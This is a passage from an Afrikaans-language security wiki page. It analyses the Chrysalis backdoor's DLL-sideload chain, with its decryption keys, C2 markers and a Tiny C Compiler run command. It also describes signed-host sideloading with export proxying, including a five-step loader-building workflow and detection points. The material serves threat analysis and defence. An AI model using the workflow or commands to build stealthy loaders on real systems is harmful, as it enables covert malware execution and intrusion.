## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Gevallestudie: NSIS-dropper + Bitdefender Submission Wizard-sideload (Chrysalis)

’n Onlangse Lotus Blossom-inbraak het ’n vertroude opdateringsketting misbruik om ’n NSIS-verpakte dropper af te lewer wat ’n DLL-sideload plus loonvragte wat volledig in die geheue loop, voorberei het.<sup>[[13]](#references)</sup>

Aanvalsvloei
- `update.exe` (NSIS) skep `%AppData%\Bluetooth`, merk dit as **HIDDEN**, plaas ’n hernoemde Bitdefender Submission Wizard `BluetoothService.exe`, ’n kwaadwillige `log.dll` en ’n geënkripteerde blob `BluetoothService` daar, en begin dan die EXE.
- Die gasheer-EXE voer `log.dll` in en roep `LogInit`/`LogWrite` aan. `LogInit` laai die blob met mmap; `LogWrite` dekripteer dit met ’n pasgemaakte LCG-gebaseerde stroom (**0x19660D** / **0x3C6EF35F** as konstantes, sleutelmateriaal afgelei van ’n vorige hash), oorskryf die buffer met gewone-teks-skeldkode, maak tydelike hulpbronne vry en spring daarnaont.
- Om ’n IAT te vermy, los die laaier API's op deur uitvoernaamwaardes te hasheer met **FNV-1a-basis 0x811C9DC5 + priemgetal 0x1000193**, en daarna ’n Murmur-agtige avalanche (**0x85EBCA6B**) toe te pas en dit met gesoute teikenhashes te vergelyk.

Hoofskeldkode (Chrysalis)
- Dekripteer ’n PE-agtige hoofmodule deur oor vyf passe herhaaldelik optel/XOR/aftrek met sleutel `gQ2JR&9;` toe te pas, en laai dan `Kernel32.dll` → `GetProcAddress` dinamies om die invoeroplossing te voltooi.
- Herstel DLL-naamstringe tydens looptyd met transformasies wat elke karakter se bisse roteer en XOR toepas, en laai dan `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Gebruik ’n tweede oplosser wat die **PEB → InMemoryOrderModuleList** deurloop, elke uitvoertabel in blokke van 4 grepe ontleed met Murmur-agtige vermenging, en slegs na `GetProcAddress` terugval as die hash nie gevind word nie.

Ingebedde konfigurasie en C2
- Die konfigurasie is in die afgelaaide `BluetoothService`-lêer by **offset 0x30808** (grootte **0x980**) en word met RC4 en sleutel `qwhvb^435h&*7` gedekripteer, wat die C2-URL en User-Agent onthul.
- Bakenboodskappe bou ’n gasheerprofiel met punte as skeidingstekens, plaas merker `4Q` daarvoor, en enkripteer dit dan met RC4 en sleutel `vAuig34%^325hGV` voordat dit via HTTPS met `HttpSendRequestA` gestuur word. Antwoorde word met RC4 gedekripteer en volgens ’n merkerskakelaar versprei (`4T` skeldkode, `4V` prosesuitvoering, `4W/4X` lêerskryf, `4Y` lees/eksfiltrasie, `4\\` deïnstallering, `4` skyf-/lêerenumerasie + gevalle vir stukgewyse oordrag).
- Die uitvoeringsmodus word deur CLI-argumente beheer: geen argumente = installeer volharding (diens/Run-sleutel) wat na `-i` wys; `-i` begin die self weer met `-k`; `-k` slaan die installasie oor en voer die loonvrag uit.

Alternatiewe laaier waargeneem
- Dieselfde inbraak het Tiny C Compiler afgelaai en `svchost.exe -nostdlib -run conf.c` vanaf `C:\ProgramData\USOShared\` uitgevoer, met `libtcc.dll` langsaan. Die aanvaller-verskafte C-bronkode het skeldkode ingebed, dit saamgestel en in die geheue uitgevoer sonder om ’n PE na die skyf te skryf. Reproduseer dit met:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Hierdie TCC-gebaseerde samestel-en-uitvoerfase het `Wininet.dll` tydens looptyd ingevoer en tweede-fase-shellcode vanaf ’n hardgekodeerde URL verkry, wat ’n buigsame laaier opgelewer het wat hom as ’n samestelleruitvoering voordoen.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sylaaiing van ’n ondertekende gasheer met uitvoer-proxying + gasheerdraadparkering

Sommige DLL-sylaaikettings voeg **stabiliteitsingenieurswese** by sodat die wettige gasheer lank genoeg aan die gang bly om latere fases skoon te laai, eerder as om te omval nadat die kwaadwillige DLL gelaai is.<sup>[[11]](#references)</sup>

Waargenome patroon
- Plaas ’n vertroude EXE langs ’n kwaadwillige DLL met die verwagte afhanklikheidsnaam, soos `version.dll`.
- Die kwaadwillige DLL **proxy elke verwagte uitvoer** na die werklike stelsel-DLL (byvoorbeeld `%SystemRoot%\\System32\\version.dll`), sodat invoeroplossing steeds slaag en die gasheerproses aanhou werk.
- Nadat dit gelaai is, **pas die kwaadwillige DLL die gasheer se toegangspunt aan** sodat die hooftaak in ’n oneindige `Sleep`-lus beland, eerder as om te eindig of kodepaaie uit te voer wat die proses sou beëindig.
- ’n Nuwe draad verrig die werklike kwaadwillige werk: dit dekripteer die naam of pad van die volgende-fase-DLL (RC4/XOR is algemeen) en begin dit dan met `LoadLibrary`.

Waarom dit saak maak
- Gewone DLL-proxying behou API-versoenbaarheid, maar waarborg nie dat die gasheer lank genoeg aan die gang bly vir latere fases nie.
- Om die hoofdraad in `Sleep(INFINITE)` te parkeer, is ’n eenvoudige manier om die ondertekende proses inwonend te hou terwyl die laaier dekriptering, staging of netwerk-aanvang in ’n werkdraad uitvoer.
- Om net na ’n verdagte `DllMain` te soek, sal hierdie patroon miskyk as die interessante gedrag plaasvind nadat die gasheer se toegangspunt aangepas is en ’n sekondêre draad begin.

Minimale werkvloei
1. Kopieer die ondertekende gasheer-EXE en bepaal watter DLL dit vanaf die plaaslike gids oplos.
2. Bou ’n proxy-DLL wat dieselfde funksies uitvoer en dit na die wettige DLL aanstuur.
3. Skep in `DllMain(DLL_PROCESS_ATTACH)` ’n werkdraad.
4. Pas vanaf daardie draad die gasheer se toegangspunt of die hoofdraad se starproetine aan sodat dit in ’n lus op `Sleep` bly.
5. Dekripteer die naam/konfigurasie van die volgende-fase-DLL en roep `LoadLibrary` aan, of karteer die loodsagteware handmatig in die geheue.

Verdedigingspunte
- Ondertekende prosesse wat `version.dll` of soortgelyke algemene biblioteke vanaf hul eie toepassingsgids laai, eerder as vanaf `System32`.
- Geheue-aanpassings by die prosestoegangspunt kort ná die laai van die beeld, veral spronge/aanroepe wat na `Sleep`/`SleepEx` herlei word.
- Drade wat deur ’n proxy-DLL geskep word en onmiddellik `LoadLibrary` aanroep vir ’n tweede DLL met ’n gedekripteerde naam.
- Volledige uitvoer-proxy-DLL’s wat langs verskafferuitvoerbare lêers in skryfbare staging-gidse geplaas word, soos `ProgramData`, `%TEMP%` of paaie na uitgepakte argiewe.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Red Canary – Intelligensie-insigte: Januarie 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 – Privilege Escalation met TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store – TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL-kaping](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL-kaping in Windows. Eenvoudige C-voorbeeld.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore ontplooi nuwe wanware wat Europa teiken](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Wanneer DLL-kapings Windows-hulpprogramme ontmoet](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitale dubbelgangers: Anatomie van ontwikkelende nabootsingsveldtogte wat Gh0st RAT versprei](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Belange wat saamvloei: Ontleding van bedreigingsgroepe wat ’n Suidoos-Asiatiese regering teiken](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Binne Ink Dragon: Onthulling van die aflosnetwerk en die innerlike werking van ’n geheimsinnige offensiewe operasie](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Die Chrysalis-agterdeur: ’n Diepgaande ondersoek na Lotus Blossom se gereedskapstel](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL-kapingsketting](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Naspeuring van Iranian APT Screening Serpens se spioenasieveldtogte van 2026](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Vinnig en woedend: Nimbus Manticore se operasies tydens die Iranse konflik](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Taakaksies](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 teiken Suidoos-Asiatiese regerings en kritieke infrastruktuur](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstruksie en opsporing van Windows-DLL-kaping volgens soekvolgorde met Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Bou van inheemse biblioteke met Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Inheemse uitvoere met Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Soekvolgorde vir dinamiese skakelbiblioteke](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE-formaat](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Ontbloting van ’n SectopRAT-variant wat in wettige sagteware ingebed is](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Die steel van die LIGHTSHOW (Deel Een)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operasie FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader: .NET-laairaamwerk gebaseer op XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks kaap Sogou Input Method se handelsmerkbevorderingsmeganisme](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
